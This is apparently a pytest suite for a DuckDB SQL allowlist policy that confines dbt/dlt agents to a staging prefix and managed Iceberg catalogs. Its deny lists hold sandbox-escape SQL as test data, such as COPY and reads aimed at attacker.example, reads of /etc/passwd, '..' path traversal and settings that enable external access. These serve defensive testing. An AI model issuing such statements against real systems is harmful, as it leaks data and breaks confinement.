"""Capability-scoped statement policy: what dbt/dlt need is admitted; sandbox
escapes are rejected fail-closed."""

import pytest

from api.services.statement_policy import (
    StatementNotAllowed,
    assert_statement_allowed,
    path_reads,
)

_STAGING = ["s3://warehouse/analytics/_staging/sess-1/"]
_MANAGED = {"sales", "analytics"}


# Readers that once went unchecked because they were missing from the list.
_NEWLY_CONFINED = (
    "read_duckdb",
    "read_avro",
    "read_postgres_binary",
    "read_json_objects",
    "read_json_objects_auto",
    "parquet_file_metadata",
    "parquet_full_metadata",
    "parquet_kv_metadata",
    "parquet_bloom_probe",
    "parquet_page_index",
    "avro_metadata",
    "read_single_avro_file",
    "read_single_csv_file",
    "read_single_json_file",
    "read_single_parquet_file",
)


def _check(sql: str) -> None:
    assert_statement_allowed(sql, staging_prefixes=_STAGING, managed_catalogs=_MANAGED)


ALLOWED = [
    "SELECT 1",
    "SELECT * FROM sales.analytics.orders WHERE n > 1",
    "INSERT INTO t SELECT 1",
    "UPDATE t SET n = 1",
    "DELETE FROM t WHERE n = 1",
    "CREATE TABLE t AS SELECT 1 AS n",
    "ALTER TABLE t ADD COLUMN c INTEGER",
    "DROP TABLE t",
    "USE sales.analytics",
    "BEGIN TRANSACTION",
    "COMMIT",
    "ROLLBACK",
    "SET timezone = 'UTC'",
    "SET search_path = 'analytics'",
    "COPY t TO 's3://warehouse/analytics/_staging/sess-1/out.parquet' (FORMAT PARQUET)",
    "COPY t FROM 's3://warehouse/analytics/_staging/sess-1/in.parquet' (FORMAT PARQUET)",
    "SELECT * FROM read_parquet('s3://warehouse/analytics/_staging/sess-1/x.parquet')",
    # Every file reader is confined the same way, and staging is still allowed.
    *(
        f"SELECT * FROM {name}('s3://warehouse/analytics/_staging/sess-1/x')"
        for name in _NEWLY_CONFINED
    ),
    "ATTACH 'sales' AS sales (TYPE ICEBERG)",
    "ATTACH 'sales' (TYPE ICEBERG)",
    "ATTACH IF NOT EXISTS 'sales' AS SALES (TYPE ICEBERG)",
    # A URL-looking string as data (not a file arg) is fine.
    "SELECT 'http://not-a-file' AS c",
    # DESCRIBE is read-only introspection dbt relies on for column metadata.
    "DESCRIBE sales.analytics.orders",
    'DESCRIBE "sales"."analytics"."orders"',
    # DESCRIBE as a subquery — how dlt and dbt actually wrap it, since
    # `information_schema.columns` cannot introspect Iceberg relations.
    "SELECT column_name, column_type FROM (DESCRIBE sales.analytics.orders)",
    # The remaining read-only introspection statements. They return a result grid
    # and change nothing, and the single-shot `sql_guard` path has always allowed
    # them (DuckDB types them `StatementType.SELECT`).
    "SHOW TABLES",
    "SHOW ALL TABLES",
    "SUMMARIZE sales.analytics.orders",
    "PRAGMA version",
    "PRAGMA table_info('sales.analytics.orders')",
    "PRAGMA database_list",
    "PRAGMA show_tables",
    # A quoted name is the same pragma, read the same way.
    "PRAGMA \"table_info\"('sales.analytics.orders')",
    # TRUNCATE is DuckDB's alias for DELETE FROM without a WHERE; dbt's seed
    # reset emits it. Both the `TABLE` and the bare form parse to TruncateTable.
    "TRUNCATE TABLE sales.analytics.orders",
    "TRUNCATE orders",
    "ALTER TABLE sales.analytics.orders SET SORTED BY (ordered_on DESC NULLS LAST, id)",
    "ALTER TABLE sales.analytics.orders RESET SORTED BY",
    "CREATE TABLE sales.analytics.sorted SORTED BY (id) AS SELECT 1 AS id",
    "CREATE TABLE sales.analytics.sorted (id INTEGER) SORTED BY (id)",
]

DENIED = [
    ("COPY t TO 'http://attacker.example/x.parquet'", "copy_path"),
    ("COPY t TO '/etc/passwd'", "copy_path"),
    ("COPY t TO 's3://other-bucket/x.parquet'", "copy_path"),
    ("SET memory_limit = '8GB'", "set_name"),
    ("SET enable_external_access = true", "set_name"),
    ("SET disabled_filesystems = ''", "set_name"),
    ("INSTALL httpfs", "install"),
    ("LOAD spatial", "command"),
    ("ATTACH 'evil.db' AS evil", "attach_target"),
    ("ATTACH 'other' AS other (TYPE ICEBERG)", "attach_target"),
    # The grant check knows a catalog by its alias, so a managed catalog under
    # another name would be checked as that name: a built-in one is never
    # checked, and another workspace catalog may be open.
    ("ATTACH 'sales' AS duckhaven (TYPE ICEBERG)", "attach_alias"),
    ("ATTACH 'sales' AS analytics (TYPE ICEBERG)", "attach_alias"),
    ("ATTACH 'sales' AS x", "attach_alias"),
    ("SELECT * FROM read_parquet('/etc/passwd')", "read_path"),
    ("SELECT * FROM read_csv('s3://other/x.csv')", "read_path"),
    ("SELECT * FROM read_json_auto('/tmp/x.json')", "read_path"),
    ("SELECT * FROM glob('/**')", "read_path"),
    *((f"SELECT * FROM {name}('s3://other/x')", "read_path") for name in _NEWLY_CONFINED),
    # Quoting the name must not turn the path check off.
    ("SELECT * FROM \"glob\"('s3://other/*')", "read_path"),
    ("SELECT * FROM \"read_json_auto\"('/tmp/x.json')", "read_path"),
    # sqlglot reports no table for this form while DuckDB truncates one named
    # `database`, so the grant check would never see the object.
    ("TRUNCATE DATABASE d", "truncate_database"),
    # PRAGMA is also DuckDB's spelling of SET, so admitting the row-returning
    # PRAGMAs must not admit the ones that widen the sandbox. The setting form
    # parses as the same node type, so the gate is the name.
    ("PRAGMA memory_limit = '8GB'", "pragma_name"),
    ("PRAGMA memory_limit='8GB'", "pragma_name"),
    ("PRAGMA threads = 8", "pragma_name"),
    ("PRAGMA enable_external_access = true", "pragma_name"),
    # A valueless state toggle: no `=` to key off, so the name allowlist is what
    # rejects it.
    ("PRAGMA disable_verification", "pragma_name"),
    ("PRAGMA storage_info('t')", "pragma_name"),
    # Only the two argument-less SHOW forms parse as `exp.Show`; everything else
    # degrades to a raw Command and stays rejected.
    ("SHOW DATABASES", "command"),
    ("SHOW sales.analytics.orders", "command"),
    ("CALL pragma_table_info('t')", "command"),
    # A sort key is an expression, checked like any other.
    ("ALTER TABLE t SET SORTED BY (query('SELECT 1'))", "sql_string_function"),
    ("ALTER TABLE t SET SORTED BY (ducklake_snapshots(a))", "ducklake_maintenance_function"),
    ("ALTER TABLE t SET SORTED BY (read_text('/etc/passwd'))", "read_path"),
    ("ALTER TABLE __ducklake_metadata_sales.main.t SET SORTED BY (a)", "ducklake_metadata_access"),
    ("ALTER TABLE t SET SORTED BY ((SELECT s FROM secret))", "sort_key_subquery"),
    ("ALTER TABLE t SET SORTED BY (a) FROM secret", "command"),
    ("this is not sql at all ;;;", "unparseable"),
    ("", "empty"),
]


@pytest.mark.parametrize("sql", ALLOWED)
def test_allowed(sql):
    _check(sql)  # must not raise


@pytest.mark.parametrize(("sql", "rule"), DENIED)
def test_denied(sql, rule):
    with pytest.raises(StatementNotAllowed) as exc:
        _check(sql)
    assert exc.value.rule == rule


def test_multi_statement_rejected_if_any_denied():
    with pytest.raises(StatementNotAllowed) as exc:
        _check("SELECT 1; INSTALL httpfs; SELECT 2")
    assert exc.value.rule == "install"


def test_read_parquet_with_non_literal_path_is_denied():
    # A path we cannot statically verify is rejected fail-closed.
    with pytest.raises(StatementNotAllowed) as exc:
        _check("SELECT * FROM read_parquet(concat('s3://', 'x'))")
    assert exc.value.rule == "read_path"


# ── Parser divergence between sqlglot (this policy) and DuckDB (the agent) ────
#
# Each case below was verified to be a real, working DuckDB read/write that this
# policy previously admitted. They are the structural risk of an API-side-only
# policy, so they get explicit regression coverage.

DIVERGENCE_DENIED = [
    # DuckDB's replacement scan: a bare path/URL in FROM is a file read. sqlglot
    # models it exactly like a quoted identifier, so it slipped through.
    ("SELECT * FROM 'http://attacker.example/x.parquet'", "read_path"),
    ("SELECT * FROM '/etc/passwd'", "read_path"),
    ("SELECT * FROM 's3://other-bucket/secrets.parquet'", "read_path"),
    ("INSERT INTO t SELECT * FROM 'http://attacker.example/x.parquet'", "read_path"),
    # File-reading functions the original list missed.
    ("SELECT * FROM sniff_csv('http://attacker.example/a.csv')", "read_path"),
    ("SELECT * FROM parquet_metadata('http://attacker.example/a.parquet')", "read_path"),
    ("SELECT * FROM parquet_schema('/etc/passwd')", "read_path"),
    ("SELECT * FROM iceberg_scan('http://attacker.example/meta.json')", "read_path"),
    ("SELECT * FROM delta_scan('http://attacker.example/')", "read_path"),
    # `..` resolved outside the staging prefix after a naive startswith check.
    (
        "COPY (SELECT 1) TO 's3://warehouse/analytics/_staging/sess-1/../../evil.parquet'",
        "copy_path",
    ),
    (
        "SELECT * FROM read_parquet('s3://warehouse/analytics/_staging/sess-1/../../../x.parquet')",
        "read_path",
    ),
    # A relative file name is a replacement scan too: no `/` or `://` needed,
    # because DuckDB resolves it against the agent's working directory.
    ("SELECT * FROM '.hidden-file'", "read_path"),
    ("SELECT * FROM '42424242-3333-4444-5555-666666666666.parquet'", "read_path"),
    ('SELECT * FROM "local.parquet"', "read_path"),
    ("SELECT * FROM local.parquet", "read_path"),
    ("SELECT * FROM read_parquet('part-0.parquet')", "read_path"),
    ("CREATE TABLE t AS SELECT * FROM 'local.csv'", "read_path"),
    ("SELECT 1; SELECT * FROM 'local.json'", "read_path"),
    ("DESCRIBE 'local.parquet'", "read_path"),
    # sqlglot parses this argument as a string, not a table.
    ("SUMMARIZE 'local.parquet'", "read_path"),
    ("SUMMARIZE 'https://example.com/x.parquet'", "read_path"),
    # Only a write's target is a table; its source query is still a read.
    ("INSERT INTO \"events.json\" SELECT * FROM 'local.json'", "read_path"),
]


@pytest.mark.parametrize(("sql", "rule"), DIVERGENCE_DENIED)
def test_parser_divergence_escapes_are_denied(sql, rule):
    with pytest.raises(StatementNotAllowed) as exc:
        _check(sql)
    assert exc.value.rule == rule


DIVERGENCE_ALLOWED = [
    # Ordinary quoted identifiers must not be mistaken for paths — dbt quotes
    # names with spaces, case, or reserved words all the time.
    'SELECT * FROM "my table"',
    'SELECT * FROM "my cat"."my schema"."my table"',
    'SELECT "select" FROM "order"',
    # A staged file read through the replacement scan is legitimate.
    "SELECT * FROM 's3://warehouse/analytics/_staging/sess-1/part-0.parquet'",
    # `.` segments inside the staging prefix normalize back into it.
    "SELECT * FROM read_parquet('s3://warehouse/analytics/_staging/sess-1/./part-0.parquet')",
    # Names with no file shape stay ordinary identifiers.
    'SELECT * FROM "Order Lines"',
    "SELECT * FROM sales.analytics.orders_v2",
    # A staged file stays summarizable, and so does a table or a subquery.
    "SUMMARIZE 's3://warehouse/analytics/_staging/sess-1/part-0.parquet'",
    "SUMMARIZE SELECT * FROM sales.analytics.orders",
    # A write target resolves as a table, never as a file.
    'CREATE TABLE "events.json" (id INTEGER)',
    'INSERT INTO "events.json" SELECT 1',
    'DROP TABLE "events.json"',
]


def test_bare_relative_replacement_scan_is_confined():
    for sql in (
        "SELECT * FROM '.hidden-file'",
        "SELECT * FROM 'result.parquet'",
        "SUMMARIZE 'result.parquet'",
    ):
        with pytest.raises(StatementNotAllowed) as exc:
            _check(sql)
        assert exc.value.rule == "read_path"
    # Ordinary quoted identifiers without file shape stay admitted.
    _check('SELECT * FROM "my table"')
    _check('SELECT * FROM "my cat"."my schema"."my table"')


@pytest.mark.parametrize("sql", DIVERGENCE_ALLOWED)
def test_divergence_fixes_do_not_over_reject(sql):
    _check(sql)  # must not raise


def test_attach_by_polaris_name_must_use_the_slug():
    """A catalog may be attached by its Polaris name, but only under its slug."""
    managed = {"sales": "sales", "wh_sales": "sales"}
    assert_statement_allowed(
        "ATTACH 'wh_sales' AS sales (TYPE ICEBERG)",
        staging_prefixes=_STAGING,
        managed_catalogs=managed,
    )
    for sql in ("ATTACH 'wh_sales' (TYPE ICEBERG)", "ATTACH 'wh_sales' AS wh_sales"):
        with pytest.raises(StatementNotAllowed) as exc:
            assert_statement_allowed(sql, staging_prefixes=_STAGING, managed_catalogs=managed)
        assert exc.value.rule == "attach_alias"


def test_an_ambiguous_attach_name_is_refused():
    with pytest.raises(StatementNotAllowed) as exc:
        assert_statement_allowed(
            "ATTACH 'b' AS b", staging_prefixes=_STAGING, managed_catalogs={"b": None}
        )
    assert exc.value.rule == "attach_target"


@pytest.mark.parametrize(
    ("sql", "reader", "path"),
    [
        (
            "SELECT * FROM read_parquet('s3://bucket/k.parquet')",
            "read_parquet()",
            "s3://bucket/k.parquet",
        ),
        (
            "SELECT * FROM read_csv('https://host.example/?d=1')",
            "read_csv()",
            "https://host.example/?d=1",
        ),
        (
            "SELECT * FROM 'https://host.example/x.parquet'",
            "FROM",
            "https://host.example/x.parquet",
        ),
        ("SELECT * FROM read_json('http://a/b.json') j", "read_json()", "http://a/b.json"),
        ("SUMMARIZE 'https://host.example/x.csv'", "SUMMARIZE", "https://host.example/x.csv"),
        ("SELECT * FROM read_parquet(path_col)", "read_parquet()", None),
    ],
)
def test_a_statement_that_reads_by_path_says_what_it_reads(sql, reader, path):
    assert path_reads(sql) == [(reader, path)]


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT * FROM sales.analytics.orders",
        "SELECT o.id FROM orders o JOIN customers c ON c.id = o.customer_id",
        "WITH t AS (SELECT 1) SELECT * FROM t",
        # Text that mentions a reader is not a read.
        "SELECT 'read_parquet('s3://x/y')' AS note",
        "SELECT * FROM orders WHERE note = 'https://host.example/x.parquet'",
        # An ordinary quoted identifier is a table, not a file.
        'SELECT * FROM "Order Items"',
        # Nothing here for the gate that runs it to refuse instead.
        "SELEC nonsense (",
        "",
    ],
)
def test_a_statement_that_reads_only_tables_reads_nothing_by_path(sql):
    assert path_reads(sql) == []


def test_a_write_that_loads_a_file_is_seen_too():
    sql = "INSERT INTO orders SELECT * FROM read_parquet('s3://bucket/new.parquet')"

    assert path_reads(sql) == [("read_parquet()", "s3://bucket/new.parquet")]


@pytest.mark.parametrize(
    ("options", "rule"),
    [
        ("TYPE ICEBERG, ENDPOINT 'http://elsewhere/'", "attach_option"),
        ("SECRET other", "attach_option"),
        ("READ_ONLY", "attach_option"),
        ("TYPE DUCKLAKE", "attach_type"),
        ("TYPE POSTGRES", "attach_type"),
    ],
)
def test_attach_takes_no_option_but_the_iceberg_type(options, rule):
    with pytest.raises(StatementNotAllowed) as exc:
        _check(f"ATTACH 'sales' AS sales ({options})")
    assert exc.value.rule == rule


@pytest.mark.parametrize("setting", ["search_path", "schema"])
def test_a_name_setting_takes_a_name_not_an_expression(setting):
    for value in ("'analytics'", "analytics", '"analytics"', "'sales.analytics'"):
        _check(f"SET {setting} = {value}")
    for value in ("'ana' || 'lytics'", "concat('ana', 'lytics')", "getvariable('x')"):
        with pytest.raises(StatementNotAllowed):
            _check(f"SET {setting} = {value}")
